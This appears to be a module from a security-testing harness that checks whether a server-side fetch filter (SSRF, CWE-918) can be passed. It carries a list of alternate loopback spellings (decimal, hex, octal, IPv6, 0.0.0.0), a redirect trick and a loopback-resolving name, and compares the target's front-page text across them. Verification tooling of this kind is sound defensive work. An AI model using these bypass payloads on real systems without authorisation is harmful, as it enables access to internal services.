"""Is there a way round the filter that keeps an SSRF from the loopback (validators.ssrf.filter_ways; CWE-918)?

The page asked for is the front page of the target itself, on its own port of 127.0.0.1. Plainly written it must be refused;
then the same address is written differently, reached by a redirect from our listener, or by a name that means the loopback.
Confirmed when the longest line of that page comes back every time for one of these and never for the plain address. Names are
`localhost` and one of the operator's own zone (collaborator.dns_zone); no public service is used.
"""
from __future__ import annotations

import contextlib
import html
import re
from typing import Any
from urllib.parse import urlsplit

from harness import global_throttle, reach_addresses as addresses
from .reach_leg import ReachLeg, without
from .value_probe import CONFIRMED, NEGATIVE, UNDECIDED, Case, Probe, Stop, returned

_WAYS = (("the short form", "127.1"), ("one decimal number", "2130706433"), ("the name localhost", "localhost"), ("IPv6", "[::1]"),
         ("an IPv4 address inside IPv6", "[::ffff:127.0.0.1]"), ("hexadecimal", "0x7f000001"), ("octal", "0177.0.0.1"),
         ("the address of every interface", "0.0.0.0"), ("another loopback address", "127.0.0.2"))
_SHORTEST = 16


class ReachFilterValidator(ReachLeg):
    name = addresses.FILTER
    finding_class = mechanism_class = "fetch_filter_bypass"
    finding_classes = {"fetch_filter_bypass", "fetch filter bypass"}
    TITLE = "The filter of a server-side fetch can be passed"

    async def reach(self, probe: Probe, listener: Any) -> Case:
        base = urlsplit(probe.exchange.url)
        port = base.port or (443 if base.scheme == "https" else 80)
        if base.scheme != "http":
            return Case(UNDECIDED, "the target speaks TLS, and its certificate is not for the loopback")
        front = await self._front(probe, f"http://{base.netloc.rpartition('@')[2]}/")
        with self._page(listener) as page, contextlib.ExitStack() as stack:
            if blind := await self.shows(probe, page):
                return blind
            plain = f"http://127.0.0.1:{port}/"
            refused = await probe.ask(plain)
            lines = sorted({t for raw in re.split(r"[<>\r\n]", front) if len(t := html.unescape(raw).strip()) >= _SHORTEST}, key=len)
            if not lines:
                return Case(UNDECIDED, "the target's front page has no line to know it by")
            if returned(lines[-1], refused.body) and not returned(lines[-1], page.first.body):
                return Case(NEGATIVE, "the plain address of the loopback is fetched as well: there is no filter to pass")
            mark = next((t for t in reversed(lines) if not returned(t, refused.body) and not returned(t, page.first.body)), None)
            if mark is None:
                return Case(UNDECIDED, "every answer holds the lines of the target's front page")
            self._field = re.escape(mark)
            ways = [(what, f"http://{host}:{port}/") for what, host in _WAYS]
            ways.insert(1, ("a redirect from our listener", stack.enter_context(
                listener.redirect(plain, run=self.run_context, own_port=port)).url))
            if getattr(getattr(listener, "settings", None), "dns_zone", ""):
                name = stack.enter_context(listener.loopback_name())
                addresses.open_address(self.run_context, name, port)
                ways.append(("a name that resolves to the loopback", f"http://{name}:{port}/"))
            else:
                probe.untested.append("a name of our own that resolves to the loopback: collaborator.dns_zone is not set")
            for what, address in ways:
                if not self.room(probe, what):
                    continue
                out = await probe.ask(address)

                def fits(answer: Any, address: str = address) -> bool:
                    return mark in without(address, answer.body)
                if not fits(out):
                    continue
                if not await self.stands(probe, address, fits, page, plain):
                    return Case(NEGATIVE, "the target's front page came once, but not every time or for the plain address as well")
                return Case(CONFIRMED, f"{plain} is refused, and the same page is fetched by {what}",
                            f"{address} gave the line {mark[:120]!r} of the target's own front page every time, {plain} never did, and a "
                            f"page of our listener came back as it is. {probe.repeats} requests a side in a random order all agreed.",
                            out, (refused, page.first))
        return Case(NEGATIVE, "no other spelling of the loopback was fetched")

    async def _front(self, probe: Probe, url: str) -> str:
        """The target's front page, read by ourselves and without a login."""
        from harness.run_context import TypedRequest
        await global_throttle.acquire(self.run_context)
        out = await self.run_context.target_transport().execute(
            TypedRequest("GET", url, answer_note=self.answer_note), capability=self.name, case_ref=probe.finding.finding_id or "", max_redirects=0)
        if not out.ok:
            raise Stop("the target's front page could not be read")
        return out.body or ""


__all__ = ["ReachFilterValidator"]
